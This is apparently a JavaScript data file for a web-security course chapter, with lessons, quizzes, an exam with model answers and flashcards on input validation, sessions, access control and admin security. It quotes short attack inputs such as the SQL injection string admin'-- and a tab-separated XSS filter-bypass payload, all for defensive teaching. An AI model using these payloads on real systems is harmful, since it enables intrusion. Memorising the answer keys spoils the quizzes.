          o: [['Blacklist filters can be bypassed with trivial adjustments', 'Correct.'], ['Whitelists are too strict', 'This is a blacklist.'], ['Parameterized queries are broken', 'No parameterized query here.'], ['The database is case-sensitive', 'The filter was case-sensitive; the database was not.']],
          k: 'Trivial bypass → blacklist weakness.' },
        { id: 'c5l7q3', l: 'c5l7', q: 'With a whitelist strict to [a-zA-Z0-9_-], which username is valid?',
          o: [['Valid_User99', 'Correct.'], ['José', 'Accented letter not allowed.'], ['Alaa\'_1', 'Apostrophe not allowed.'], ['Eve!@#', 'Special characters not allowed.']],
          k: 'Only letters, digits, _ and -.' },
        { id: 'c5l7q4', l: 'c5l7', q: 'What is the main drawback of the whitelist approach on the slide?',
          o: [['It is impractical for some data, such as names with special characters', 'Correct.'], ['It is the least effective approach', 'That is the blacklist.'], ['It must be updated for every new attack', 'That is the blacklist.'], ['It runs only in the browser', 'Not true.']],
          k: 'Rejects real names.' },
        { id: 'c5l7q5', l: 'c5l7', q: 'HTML-encoding user input so <script> is displayed as text instead of running is an example of:',
          o: [['Sanitization', 'Correct.'], ['Blacklisting', 'Encoding is not blocking.'], ['Whitelisting', 'Whitelisting rejects input.'], ['Semantic checks', 'Semantic checks verify the data fits the user.']],
          k: 'Encode → sanitization.' },
        { id: 'c5l7q6', l: 'c5l7', q: 'An XSS filter removes spaces before attributes, but <img%09onerror=alert(1) src=a> still works. What trick is used?',
          o: [['A nonstandard character (tab, %09) between expressions to disrupt tokenizing', 'Correct.'], ['Changing letter case', 'No case change here.'], ['An equivalent math expression', 'That is or 2=2.'], ['A different function name', 'That is prompt instead of alert.']],
          k: 'Tab instead of space.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l8',
      t: 'Safe Data Handling and Semantic Checks',
      src: 'Slides 40-42',
      body: `
<h4>4. Safe data handling</h4>
<p>Prevents vulnerabilities by making sure user data is <b>processed securely</b>. Instead of relying only on validation or sanitization, it guarantees that <b>even malicious input cannot cause harm</b> because of how the application processes it. The main example: <b>parameterized queries</b> against SQL injection.</p>
<div class="two">
<div class="card"><h5>Vulnerable</h5><p><code>"SELECT * FROM users WHERE username = '" + userInput + "' AND password = '" + password + "';"</code></p><p>Input <code>admin'--</code> turns the rest of the query into a comment and logs in as admin.</p></div>
<div class="card"><h5>Safe (parameterized)</h5><p>Python: <code>cursor.execute("SELECT * FROM users WHERE username = ? AND password = ?", (username, password))</code></p><p>PHP: <code>mysqli_prepare</code> with <code>?</code> placeholders, then <code>mysqli_stmt_bind_param($stmt, "ss", $username, $password)</code>.</p></div>
</div>
<p>The <b>placeholders (?)</b> make sure the input is <b>treated as a value, not executed as SQL code</b>.</p>
<div class="ex"><b>Why it works.</b> With a parameterized query the database receives the query structure first, then the values separately. <code>admin'--</code> is searched for as a literal username containing a quote and two dashes. There is no user with that name, so login fails.</div>

<h4>5. Semantic checks</h4>
<p>Make sure submitted data is <b>valid for the user submitting it</b>. The input can be perfectly well-formed and still be an attack. Essential against <b>logical attacks</b>, such as modifying hidden form fields.</p>
<div class="tbl"><table>
<tr><th>Attack type</th><th>Example</th><th>Semantic check</th></tr>
<tr><td>ID parameter tampering</td><td><code>user_id=1001</code> → <code>1002</code> to view another profile</td><td>Verify the user_id matches the <b>logged-in user</b></td></tr>
<tr><td>Privilege escalation</td><td>Modifying a role value in a form to gain admin</td><td>Only authorized users can assign roles</td></tr>
<tr><td>Price manipulation</td><td>Changing a price from $100 to $1 in checkout</td><td>Validate prices <b>on the server</b>, not just the front end</td></tr>
</table></div>
<div class="trap"><b>Why validation misses these.</b> <code>user_id=1002</code> passes every whitelist: it is a number in the right range. Only a semantic check ("does 1002 belong to <i>you</i>?") catches it.</div>

<h4>Summary of the five approaches</h4>
<div class="tbl"><table>
<tr><th>Approach</th><th>Pros</th><th>Cons</th></tr>
<tr><td><b>Reject known bad</b></td><td>Simple to implement; quickly blocks known patterns</td><td>Least effective; misses encoded or new attacks; needs constant updates</td></tr>
<tr><td><b>Accept known good</b></td><td>Most effective when feasible; only predefined safe input accepted</td><td>Valid input (names with apostrophes) may be rejected; not suitable for all inputs (passwords, search fields, emails)</td></tr>
<tr><td><b>Sanitization</b></td><td>Highly effective general solution; allows handling potentially unsafe data (HTML encoding against XSS)</td><td>Complex with multiple kinds of malicious input; may need boundary validation</td></tr>
<tr><td><b>Safe data handling</b></td><td>Prevents vulnerabilities by enforcing secure processing (parameterized queries)</td><td>Not applicable to all tasks; requires careful design and implementation</td></tr>
<tr><td><b>Semantic checks</b></td><td>Prevents unauthorized access by validating input context (account belongs to the user)</td><td>More complex validation logic; harder to implement and maintain</td></tr>
</table></div>`,
      quiz: [
        { id: 'c5l8q1', l: 'c5l8', q: 'Using parameterized queries to prevent SQL injection is an example of which approach?',
          o: [['Safe data handling', 'Correct.'], ['Sanitization', 'Sanitization modifies the input; parameterization keeps it as a value.'], ['Reject known bad', 'Nothing is blocked.'], ['Semantic checks', 'Not about whether the data belongs to the user.']],
          k: 'Parameterized → safe data handling.' },
        { id: 'c5l8q2', l: 'c5l8', q: 'Why do placeholders (?) prevent SQL injection?',
          o: [['User input is treated as a value, not executed as SQL code', 'Correct.'], ['They delete all quotes from the input', 'That would be sanitization.'], ['They encrypt the input before sending it', 'No encryption.'], ['They block the word SELECT', 'That is a blacklist.']],
          k: 'Value, not code.' },
        { id: 'c5l8q3', l: 'c5l8', q: 'In an online shop, a user changes the hidden price field from 100 to 1 before checkout. Which defense from the slides stops this?',
          o: [['A semantic check: validate prices on the server side, not only in the front end', 'Correct.'], ['A whitelist allowing only digits', '1 is digits only and passes.'], ['HTML encoding', 'Encoding does not fix the price.'], ['Parameterized queries', 'The query is safe; the logic is the problem.']],
          k: 'Logic attack → semantic check.' },
        { id: 'c5l8q4', l: 'c5l8', q: 'Which approach is described as "most effective when feasible" in the summary table?',
          o: [['Accept known good (whitelist)', 'Correct.'], ['Reject known bad', 'Least effective.'], ['Sanitization', 'Described as a highly effective general solution.'], ['Semantic checks', 'Described as preventing unauthorized access by context.']],
          k: 'Whitelist when feasible.' },
        { id: 'c5l8q5', l: 'c5l8', q: 'Why is a whitelist not suitable for all input types?',
          o: [['Inputs like passwords, search fields and emails may legitimately contain many characters', 'Correct.'], ['Whitelists are easy to bypass with SeLeCt', 'That is a blacklist problem.'], ['Whitelists require constant updates for new attacks', 'That is a blacklist problem.'], ['Whitelists cannot run on the server', 'They can.']],
          k: 'Passwords, searches, emails.' },
        { id: 'c5l8q6', l: 'c5l8', q: 'The input admin\'-- is sent to a parameterized login query. What happens?',
          o: [['It is treated as a literal username, so no matching user is found and login fails', 'Correct.'], ['It comments out the password check and logs in as admin', 'That happens only with string concatenation.'], ['The database crashes', 'No crash.'], ['The quote is removed and the user logs in as admin', 'Parameterization does not change the input.']],
          k: 'Literal value → no bypass.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l9',
      t: 'Handling Attackers',
      src: 'Slides 43-46',
      body: `
<p><b>Handling attackers</b> means the strategies, tools, and practices used to <b>detect, mitigate, and respond</b> to threats. Applications must be designed <b>assuming they will be targeted by skilled attackers</b>. Four key measures:</p>
<div class="tbl"><table>
<tr><th>Measure</th><th>What it means</th></tr>
<tr><td><b>Handling errors</b></td><td>Error messages must not reveal sensitive information; use <b>generic error responses</b> to avoid exposing system details</td></tr>
<tr><td><b>Maintaining audit logs</b></td><td>Log suspicious activity (failed logins, unusual requests); logs must be <b>secure and tamper-proof</b></td></tr>
<tr><td><b>Alerting administrators</b></td><td><b>Real-time alerts</b> for detected threats; notify security teams of possible breaches or anomalies</td></tr>
<tr><td><b>Reacting to attacks</b></td><td>Automatically block or limit malicious activity (<b>rate limiting, IP blocking</b>); <b>account lockouts</b> for repeated failed logins</td></tr>
</table></div>
<div class="ex"><b>Handling errors.</b> Bad: <code>SQLSTATE[42S22]: Unknown column 'pasword' in /var/www/app/login.php line 42</code> (reveals the database, file path, and code). Good: "Something went wrong. Please try again." with the details written only to the server log.</div>

<h4>Scenarios from the slides</h4>
<div class="tbl"><table>
<tr><th>Scenario</th><th>Risk</th><th>Fix</th></tr>
<tr><td>Session cookie without <b>HttpOnly</b> and <b>Secure</b></td><td>Stolen through XSS or MitM</td><td><code>Set-Cookie: session_id=abc123; HttpOnly; Secure; SameSite=Strict</code></td></tr>
<tr><td><b>Directory listing</b> left on: <code>/uploads/</code> shows every uploaded file</td><td>Attackers access private files that should not be exposed</td><td>Disable directory listing on the web server; use proper file permissions</td></tr>
<tr><td><code>Access-Control-Allow-Origin: *</code></td><td>The app accepts requests from <b>any origin</b></td><td>Restrict <b>CORS</b> to trusted domains (<code>Access-Control-Allow-Origin: https://trusted-site.com</code>); use tokens or authentication headers to validate requests</td></tr>
</table></div>
<p><b>CORS</b> (Cross-Origin Resource Sharing) is the browser rule set that decides which other websites are allowed to read responses from your server.</p>
<div class="trap"><b>Logging vs alerting.</b> A log only records. If nobody reads it, a brute-force attack still goes unnoticed. Alerting is what turns a log entry into a human reaction.</div>`,
      quiz: [
        { id: 'c5l9q1', l: 'c5l9', q: 'A login page shows "SQL error: Unknown column \'pasword\' in /var/www/login.php". Which handling-attackers measure is missing?',
          o: [['Handling errors: use generic error responses', 'Correct.'], ['Maintaining audit logs', 'Logging is server-side; the problem is what the user sees.'], ['Alerting administrators', 'Not the issue shown.'], ['Reacting to attacks', 'Not the issue shown.']],
          k: 'Revealing details → error handling.' },
        { id: 'c5l9q2', l: 'c5l9', q: 'What property must audit logs have according to the slide?',
          o: [['Secure and tamper-proof', 'Correct.'], ['Publicly readable', 'No.'], ['Deleted every hour', 'No.'], ['Stored only in the browser', 'No.']],
          k: 'Tamper-proof.' },
        { id: 'c5l9q3', l: 'c5l9', q: 'Which of these is an example of "reacting to attacks"?',
          o: [['Rate limiting and IP blocking', 'Correct, plus account lockout.'], ['Showing a stack trace', 'A vulnerability.'], ['Disabling all logs', 'The opposite.'], ['Using DAC', 'An access control model.']],
          k: 'Block / limit / lock.' },
        { id: 'c5l9q4', l: 'c5l9', q: 'Visiting /uploads/ shows a list of every file users uploaded. What is the slide\'s fix?',
          o: [['Disable directory listing and use proper file permissions', 'Correct.'], ['Rename the folder to /files/', 'Still listed.'], ['Add SameSite=Strict to cookies', 'Not related.'], ['Use a blacklist for file names', 'Not the fix.']],
          k: 'Turn off listing.' },
        { id: 'c5l9q5', l: 'c5l9', q: 'Why is Access-Control-Allow-Origin: * dangerous?',
          o: [['It allows requests from any origin', 'Correct. Restrict CORS to trusted domains.'], ['It blocks all browsers', 'The opposite.'], ['It disables HTTPS', 'Not related.'], ['It makes cookies HttpOnly', 'Not related.']],
          k: '* = any origin.' },
        { id: 'c5l9q6', l: 'c5l9', q: 'Applications should be designed with which assumption, according to the slide?',
          o: [['They will be targeted by skilled attackers', 'Correct.'], ['Only insiders will attack them', 'Not the assumption.'], ['Attackers will give up after one failure', 'Not the assumption.'], ['Firewalls will stop all attacks', 'Not the assumption.']],
          k: 'Assume skilled attackers.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l10',
      t: 'Application Management',
      src: 'Slides 47-49',
      body: `
<p>Administrative functions let authorized users <b>manage accounts, monitor activity, perform diagnostics, and configure settings</b>. They are also a <b>critical attack surface</b> for privilege escalation and <b>full application compromise</b>.</p>
<div class="ex"><b>Slide scenario.</b> An attacker keeps trying passwords, and the system raises <b>no alerts</b>. Why it matters: without logging, brute force and malicious activity go <b>undetected</b>. Fix: log authentication attempts, use <b>SIEM tools (Splunk, ELK)</b> to monitor logs, set up <b>real-time alerts</b>.</div>
<p><b>SIEM</b> (Security Information and Event Management) collects logs from many systems in one place and raises alerts when patterns look like an attack.</p>

<h4>Weaknesses in admin functionality</h4>
<div class="tbl"><table>
<tr><th>Weakness</th><th>Why it is dangerous</th></tr>
<tr><td><b>Weak authentication</b></td><td>Attackers can gain administrative access</td></tr>
<tr><td><b>Lack of access control</b></td><td>Admin functions not properly restricted, allowing privilege escalation</td></tr>
<tr><td><b>XSS in admin panels</b></td><td>If the admin interface shows user content insecurely, scripts run in the admin's browser and <b>hijack administrator sessions</b></td></tr>
<tr><td><b>Insufficient security testing</b></td><td>Admin features are often tested <b>less rigorously</b>, yet they run <b>high-risk operations</b> (file access, system commands)</td></tr>
</table></div>
<div class="ex"><b>XSS in the admin panel.</b> A customer submits a support ticket whose subject is a script. Customers never see the subject, but the admin's ticket list displays it unencoded. When the admin opens the list, the script sends the admin's session cookie to the attacker. Now the attacker <i>is</i> the admin.</div>

<h4>Mitigation strategies</h4>
<p>Strong authentication with <b>MFA</b> for admin access · <b>Strict access control</b> to prevent privilege escalation · <b>Thorough security testing</b>, including penetration testing of admin functions · <b>Sanitize and validate</b> all user-generated input to prevent XSS and injection</p>
<blockquote>Since admin interfaces control the entire application, securing them is crucial to preventing <b>full system compromise</b>.</blockquote>`,
      quiz: [
        { id: 'c5l10q1', l: 'c5l10', q: 'Which tools does the slide name for monitoring logs?',
          o: [['SIEM tools such as Splunk and ELK', 'Correct.'], ['Nmap and Wireshark', 'Scanning and sniffing.'], ['Burp Suite Sequencer', 'Session token analysis.'], ['VeraCrypt and CipherShed', 'Encryption.']],
          k: 'SIEM: Splunk, ELK.' },
        { id: 'c5l10q2', l: 'c5l10', q: 'A support ticket\'s subject contains a script that runs when the admin views the ticket list, stealing the admin\'s session. Which admin weakness is this?',
          o: [['XSS in admin panels', 'Correct.'], ['Weak authentication', 'The admin logged in normally.'], ['Lack of access control', 'The script runs with the admin\'s legitimate rights.'], ['Directory listing', 'Not related.']],
          k: 'User content in admin view → XSS.' },
        { id: 'c5l10q3', l: 'c5l10', q: 'Why does the slide warn about insufficient security testing of admin features?',
          o: [['They are often tested less rigorously, yet they perform high-risk operations like file access and system commands', 'Correct.'], ['Admin features are always public', 'Not the reason.'], ['Admin features cannot be tested', 'They can.'], ['Testing admin features slows the application', 'Not the reason.']],
          k: 'Less testing + high risk.' },
        { id: 'c5l10q4', l: 'c5l10', q: 'Which mitigation does the slide recommend for admin access?',
          o: [['Strong authentication with multi-factor authentication', 'Correct.'], ['Sharing one admin password among the team', 'Weak.'], ['Disabling logs for admin actions', 'The opposite.'], ['Allowing admin access from any origin', 'The opposite.']],
          k: 'MFA for admins.' },
        { id: 'c5l10q5', l: 'c5l10', q: 'Why is securing admin interfaces crucial according to the slide?',
          o: [['They control the entire application, so a breach can mean full system compromise', 'Correct.'], ['They are used by the most customers', 'Admins are few.'], ['They are the slowest part of the app', 'Not the reason.'], ['They never contain user content', 'They often display user content.']],
          k: 'Admin = whole app.' }
      ]
    }
  ],

  groups: [
    { id: 'c5g1', after: 'c5l4', t: 'Practice: Access and Sessions', qs: [
      { id: 'c5g1q1', l: 'c5l3', q: 'An app stores its session token in localStorage. A comment field has an XSS bug. What is the combined result, and what is the fix?',
        o: [['Session hijacking through XSS; store the token in an HttpOnly cookie', 'Correct.'], ['Session fixation; regenerate the ID at login', 'The attacker steals rather than sets the token.'], ['Predictable IDs; use Burp Sequencer', 'Not about predictability.'], ['DDoS; add rate limiting', 'Not availability.']],
        k: 'JS-readable token + XSS → hijacking.' },
      { id: 'c5g1q2', l: 'c5l4', q: 'A banking site sets: Set-Cookie: sid=9f2c...; Secure; SameSite=Strict. Which attack is it still exposed to?',
        o: [['XSS reading the cookie, because HttpOnly is missing', 'Correct.'], ['Sniffing on plain HTTP', 'Secure prevents that.'], ['Cross-site sending of the cookie', 'SameSite=Strict prevents that.'], ['None; the cookie is fully protected', 'HttpOnly is missing.']],
        k: 'Missing HttpOnly → XSS.' },
      { id: 'c5g1q3', l: 'c5l3', q: 'Session IDs are SID=5001, SID=5002, SID=5003... Which vulnerability and which risk?',
        o: [['Predictable session IDs; session hijacking by guessing', 'Correct.'], ['Session fixation; sniffing', 'Not fixation.'], ['Lack of timeout; persistent backdoor', 'Not about expiry.'], ['Insecure storage; malware', 'Not about storage.']],
        k: 'Sequential → predictable.' },
      { id: 'c5g1q4', l: 'c5l2', q: 'An app has strong passwords and MFA, but its access control trusts a role value sent by the browser. What does the slide\'s "weakest link" idea predict?',
        o: [['Attackers can gain unrestricted access through the weak access control, despite strong authentication', 'Correct.'], ['Strong authentication compensates for weak access control', 'The weakest link decides.'], ['Only sessions can be attacked', 'Any weak mechanism can be.'], ['MFA prevents role tampering', 'MFA does not check roles.']],
        k: 'Weakest link wins.' },
      { id: 'c5g1q5', l: 'c5l4', q: 'A user logs out on a shared computer, but pressing "Back" and refreshing still shows their account. Which practice from the checklist is missing?',
        o: [['Invalidate sessions on logout', 'Correct.'], ['Regenerate the ID after privilege change', 'Not about logout.'], ['SameSite cookies', 'Not about logout.'], ['Absolute session lifespan only', 'Logout must kill the session immediately.']],
        k: 'Logout must kill the token.' }
    ]},
    { id: 'c5g2', after: 'c5l6', t: 'Practice: Access Control', qs: [
      { id: 'c5g2q1', l: 'c5l6', q: 'In the clinic example, a patient calls /diagnosis and adds a diagnosis to their own record. What happened?',
        o: [['Vertical privilege escalation: a patient used a doctor-only endpoint', 'Correct.'], ['Horizontal privilege escalation: another patient\'s data', 'It is a higher-privilege function.'], ['IDOR with static files', 'No file names.'], ['Session fixation', 'Not about sessions.']],
        k: 'Doctor endpoint → vertical.' },
      { id: 'c5g2q2', l: 'c5l5', q: 'Which model fits a university rule: "Lecturers can enter grades; students can only view them"?',
        o: [['RBAC', 'Correct. Access depends on the role.'], ['DAC', 'No individual owner decides.'], ['MAC', 'No clearance labels.'], ['ABAC', 'Only one attribute: the role.']],
        k: 'Role → RBAC.' },
      { id: 'c5g2q3', l: 'c5l6', q: 'GET /api/orders/88231 returns any order to any logged-in user. What is the vulnerability, and which defense from the slides fixes it?',
        o: [['IDOR; server-side check that the order belongs to the logged-in user (plus non-predictable IDs)', 'Correct.'], ['SQL injection; parameterized queries', 'Nothing is injected.'], ['XSS; HTML encoding', 'No script.'], ['CORS misconfiguration; restrict origins', 'The user is on the same site.']],
        k: 'Exposed ID, no check → IDOR.' },
      { id: 'c5g2q4', l: 'c5l5', q: 'In "a nurse reads a patient file", identify the subject, the object, and the access rule.',
        o: [['Subject: the nurse · Object: the patient file · Rule: nurses may read files of their assigned patients', 'Correct.'], ['Subject: the file · Object: the nurse · Rule: read', 'Swapped.'], ['Subject: the hospital · Object: the database server · Rule: the firewall', 'Not the components.'], ['Subject: the patient · Object: the nurse · Rule: consent', 'Not the components.']],
        k: 'Who → what → rule.' },
      { id: 'c5g2q5', l: 'c5l6', q: 'Which statement best describes the relationship between IDOR and privilege escalation?',
        o: [['IDOR is a way in (an exposed reference without a check); it can lead to horizontal or vertical escalation', 'Correct.'], ['IDOR only leads to vertical escalation', 'The slide shows it leads to horizontal too.'], ['IDOR and horizontal escalation are unrelated', 'The slide\'s example connects them.'], ['IDOR is a type of session attack', 'It is an access control flaw.']],
        k: 'IDOR → either escalation.' }
    ]},
    { id: 'c5g3', after: 'c5l10', t: 'Practice: Input, Attackers, Admin', qs: [
      { id: 'c5g3q1', l: 'c5l8', q: 'A comment box must accept any text, including quotes and angle brackets, and display it on the page. Which approach fits best, and why?',
        o: [['Sanitization (HTML encoding on output), because a whitelist would reject valid comments', 'Correct.'], ['Whitelist [a-zA-Z0-9], because it blocks all scripts', 'It would reject normal punctuation.'], ['Blacklist <script>, because it is simple', 'Easy to bypass.'], ['Semantic checks, because comments belong to users', 'The XSS risk is about encoding.']],
        k: 'Free text displayed → encode.' },
      { id: 'c5g3q2', l: 'c5l8', q: 'A transfer form sends from_account=7781. A user changes it to someone else\'s account number, and the transfer succeeds. Which approach was missing?',
        o: [['Semantic checks: verify the account belongs to the logged-in user', 'Correct.'], ['Parameterized queries', 'The query may be safe; the logic is wrong.'], ['Blacklisting special characters', 'The number has no special characters.'], ['HTML encoding', 'Not a display problem.']],
        k: 'Valid format, wrong owner → semantic.' },
      { id: 'c5g3q3', l: 'c5l9', q: 'A company logs every failed login, but nobody looks at the logs, and a brute-force attack runs for a week. Which measure was missing?',
        o: [['Alerting administrators in real time (for example via a SIEM)', 'Correct.'], ['Maintaining audit logs', 'Logs existed.'], ['Handling errors', 'Not the issue.'], ['Whitelisting input', 'Not the issue.']],
        k: 'Logs without alerts.' },
      { id: 'c5g3q4', l: 'c5l7', q: 'Which input approach must be updated constantly to stay effective?',
        o: [['Reject known bad (blacklist)', 'Correct. New attack patterns keep appearing.'], ['Accept known good', 'Defines what is allowed; does not chase attacks.'], ['Safe data handling', 'Structural, not pattern-based.'], ['Semantic checks', 'Based on business logic.']],
        k: 'Blacklist chases attacks.' },
      { id: 'c5g3q5', l: 'c5l10', q: 'Which TWO mitigations directly address XSS in an admin panel?',
        o: [['Sanitize and validate user-generated input, and protect admin session cookies with HttpOnly', 'Correct.'], ['Add more admin accounts, and disable logging', 'Makes things worse.'], ['Use DAC, and allow any CORS origin', 'Not related, and CORS * is dangerous.'], ['Increase session lifetime, and show detailed errors', 'Makes things worse.']],
        k: 'Encode input + HttpOnly.' }
    ]}
  ],

  exam: [
    { id: 'c5x1', l: 'c5l1', q: 'Which core mechanism prevents malformed input from causing undesirable behavior?',
      o: [['Handling user input', 'Correct.'], ['Handling user access', 'Unauthorized access.'], ['Handling attackers', 'Responding to attacks.'], ['Application management', 'Admin functions.']],
      k: 'Input.' },
    { id: 'c5x2', l: 'c5l3', q: 'Which cookie-based method is the standard way to transmit session tokens?',
      o: [['HTTP cookies', 'Correct.'], ['Email attachments', 'No.'], ['DNS records', 'No.'], ['Hidden PDF fields', 'No.']],
      k: 'Cookies.' },
    { id: 'c5x3', l: 'c5l3', q: '"Once I have your session ID, I am you." This describes:',
      o: [['Session hijacking', 'Correct.'], ['Session fixation', 'Fixation gives the ID before login.'], ['IDOR', 'Object references.'], ['Brute force', 'Password guessing.']],
      k: 'Hijacking.' },
    { id: 'c5x4', l: 'c5l4', q: 'Sessions should be invalidated on all of the following EXCEPT:',
      o: [['Viewing the home page', 'Correct.'], ['Logout', 'Listed.'], ['Password reset', 'Listed.'], ['Concurrent login', 'Listed.']],
      k: 'Logout, reset, updates, concurrent login.' },
    { id: 'c5x5', l: 'c5l5', q: 'MAC stands for:',
      o: [['Mandatory Access Control', 'Correct.'], ['Managed Account Control', 'No.'], ['Multi-factor Access Check', 'No.'], ['Media Access Control', 'That MAC is the network address, not this chapter.']],
      k: 'Mandatory.' },
    { id: 'c5x6', l: 'c5l5', q: 'In access control, the resources that require protection are called:',
      o: [['Objects', 'Correct.'], ['Subjects', 'Requesters.'], ['Access rules', 'Policies.'], ['Roles', 'RBAC concept.']],
      k: 'Objects.' },
    { id: 'c5x7', l: 'c5l6', q: 'Force browsing to restricted endpoints is listed under:',
      o: [['Horizontal privilege escalation', 'Correct, with parameter tampering.'], ['Session fixation', 'No.'], ['Sanitization', 'No.'], ['Application management', 'No.']],
      k: 'Horizontal flaws.' },
    { id: 'c5x8', l: 'c5l7', q: 'If alert(\'xss\') is blocked, the slide suggests the attacker can try:',
      o: [['prompt(\'xss\')', 'Correct.'], ['SeLeCt', 'SQL bypass.'], ['or 2=2--', 'SQL bypass.'], ['fgets()', 'C function.']],
      k: 'Different function.' },
    { id: 'c5x9', l: 'c5l8', q: 'Which approach is essential for detecting logical attacks such as modifying hidden form fields?',
      o: [['Semantic checks', 'Correct.'], ['Reject known bad', 'Pattern-based.'], ['Sanitization', 'Encoding.'], ['Directory listing', 'A misconfiguration.']],
      k: 'Semantic.' },
    { id: 'c5x10', l: 'c5l9', q: 'Error messages should:',
      o: [['Be generic and not reveal system details', 'Correct.'], ['Show the full stack trace to help users', 'Leaks information.'], ['Include the SQL query', 'Leaks information.'], ['Be turned off entirely', 'Users still need a generic message.']],
      k: 'Generic.' },
    { id: 'c5x11', l: 'c5l9', q: 'The secure CORS configuration on the slide is:',
      o: [['Access-Control-Allow-Origin: https://trusted-site.com', 'Correct.'], ['Access-Control-Allow-Origin: *', 'Dangerous.'], ['Set-Cookie: HttpOnly', 'A cookie flag, not CORS.'], ['No header at all, with directory listing on', 'Not the slide.']],
      k: 'Specific trusted domain.' },
    { id: 'c5x12', l: 'c5l10', q: 'Which is listed as a weakness of admin functionality?',
      o: [['Insufficient security testing', 'Correct.'], ['Too much MFA', 'Not a weakness.'], ['Strict access control', 'A mitigation.'], ['Tamper-proof logs', 'A good practice.']],
      k: 'Less tested.' },
    { id: 'c5x13', l: 'c5l3', open: true, q: 'List the six session management vulnerabilities from the slides. For each, explain it in one sentence and give one defense.',
      m: '<p><b>Predictable session IDs</b>: sequential, time-based or meaningful tokens can be guessed. Defense: random, unpredictable, unique tokens (test with Burp Sequencer).</p><p><b>Session fixation</b>: the attacker sets the ID before login and the victim logs in with it. Defense: regenerate the session ID after login.</p><p><b>Session hijacking</b>: the attacker steals a valid token via XSS, sniffing or social engineering. Defense: HttpOnly and Secure cookies, HTTPS site-wide.</p><p><b>Insecure token storage</b>: tokens in localStorage/sessionStorage or plaintext are readable by XSS or malware. Defense: HttpOnly cookies.</p><p><b>Lack of session timeout</b>: logout does not invalidate, no timeout, sensitive events do not kill sessions. Defense: idle (15-30 min) and absolute (6-12 h) timeouts; invalidate on logout, password reset, account updates, concurrent login.</p><p><b>Weak session ID regeneration</b>: same ID before and after login or across privilege levels, allowing fixation and privilege escalation. Defense: regenerate after login, privilege change, re-authentication.</p>' },
    { id: 'c5x14', l: 'c5l8', open: true, q: 'Describe the five approaches to handling user input, with one example and one weakness of each.',
      m: '<p><b>Reject known bad (blacklist)</b>: blocks known attack patterns. Example: block "SELECT". Weakness: least effective, easy to bypass (SeLeCt, or 2=2--, prompt(), comments, %09), needs constant updates.</p><p><b>Accept known good (whitelist)</b>: only pre-approved patterns. Example: usernames [a-zA-Z0-9_-]. Weakness: rejects valid input such as José or Alaa\'; not suitable for passwords, search fields, emails.</p><p><b>Sanitization</b>: modifies or encodes input. Example: HTML encoding to prevent XSS. Weakness: complex with multiple kinds of malicious input; may need boundary validation.</p><p><b>Safe data handling</b>: processes input so it cannot cause harm. Example: parameterized queries, where input is a value, not SQL code. Weakness: not applicable to every task; needs careful design.</p><p><b>Semantic checks</b>: ensure the data is valid for the user who sent it. Example: verify user_id matches the logged-in user; validate prices on the server. Weakness: more complex logic, harder to implement and maintain.</p>' }
  ]
});

window.COURSE.cards.push(
  { c: 5, f: 'Fundamental web security problem', b: 'All user input is untrusted.' },
  { c: 5, f: 'Four core defense mechanisms', b: 'Handling user access · handling user input · handling attackers · application management. Together they are most of the attack surface.' },
  { c: 5, f: 'Three access mechanisms', b: 'Authentication → session management → access control. Only as strong as the weakest link.' },
  { c: 5, f: 'Authentication supporting functions', b: 'Registration · account recovery · forgot password · password change.' },
  { c: 5, f: 'Why sessions?', b: 'HTTP is stateless. A token is created at login, sent with each request (usually in a cookie), and expires or is invalidated.' },
  { c: 5, f: 'Six session vulnerabilities', b: 'Predictable IDs · fixation · hijacking · insecure token storage · lack of timeout · weak ID regeneration.' },
  { c: 5, f: 'Session fixation vs hijacking', b: 'Fixation: attacker gives a known ID before login. Hijacking: attacker steals a valid ID (XSS, sniffing, social engineering).' },
  { c: 5, f: 'Predictable session IDs', b: 'Sequential/time-based (SID=1001) or meaningful (admin-20250418-001). Risks: hijacking, leakage, forgery. Test: Burp Suite Sequencer.' },
  { c: 5, f: 'Cookie flags', b: 'Secure: HTTPS only · HttpOnly: no JavaScript access · SameSite=Strict/Lax: limits cross-site sending.' },
  { c: 5, f: 'Session timeouts', b: 'Idle 15-30 minutes · absolute 6-12 hours. Invalidate on logout, password reset, account updates, concurrent login.' },
  { c: 5, f: 'DAC / MAC / RBAC / ABAC', b: 'DAC: owner decides · MAC: system decides by labels · RBAC: by role · ABAC: by user, resource and environment attributes.' },
  { c: 5, f: 'Subject, object, access rule', b: 'Subject: who requests (user, device, process) · Object: protected resource · Rule: allowed actions (read, write, delete).' },
  { c: 5, f: 'Horizontal vs vertical escalation', b: 'Horizontal: same-level user\'s data (parameter tampering, force browsing). Vertical: higher-privilege functions (weak RBAC, role in cookie, /admin, PUT/DELETE).' },
  { c: 5, f: 'IDOR', b: 'Exposed internal references (IDs, file names) without access checks. Popularized by OWASP 2007 A4. Database objects or static files.' },
  { c: 5, f: 'IDOR defenses', b: 'Authentication · server-side access checks per object · non-predictable IDs (UUID/GUID, 128-bit).' },
  { c: 5, f: 'Five input approaches', b: 'Reject known bad · accept known good · sanitization · safe data handling · semantic checks.' },
  { c: 5, f: 'Blacklist bypasses', b: 'SeLeCt · or 2=2-- · prompt() instead of alert() · comments between tokens · %09 tab instead of space.' },
  { c: 5, f: 'Safe data handling', b: 'Process input so even malicious data is harmless. Example: parameterized queries with ? placeholders; input is a value, not SQL code.' },
  { c: 5, f: 'Semantic checks', b: 'Is this data valid for this user? user_id matches the logged-in user · only authorized users assign roles · validate prices on the server.' },
  { c: 5, f: 'Handling attackers', b: 'Handle errors (generic messages) · audit logs (tamper-proof) · alert administrators (real time) · react (rate limiting, IP blocking, lockout).' },
  { c: 5, f: 'Directory listing and CORS', b: 'Disable directory listing; use file permissions. Restrict Access-Control-Allow-Origin to trusted domains, not *.' },
  { c: 5, f: 'Admin weaknesses', b: 'Weak authentication · lack of access control · XSS in admin panels · insufficient security testing.' },
  { c: 5, f: 'Admin mitigations', b: 'MFA · strict access control · thorough testing incl. pen testing · sanitize and validate input. Log attempts; SIEM (Splunk, ELK); real-time alerts.' }
);
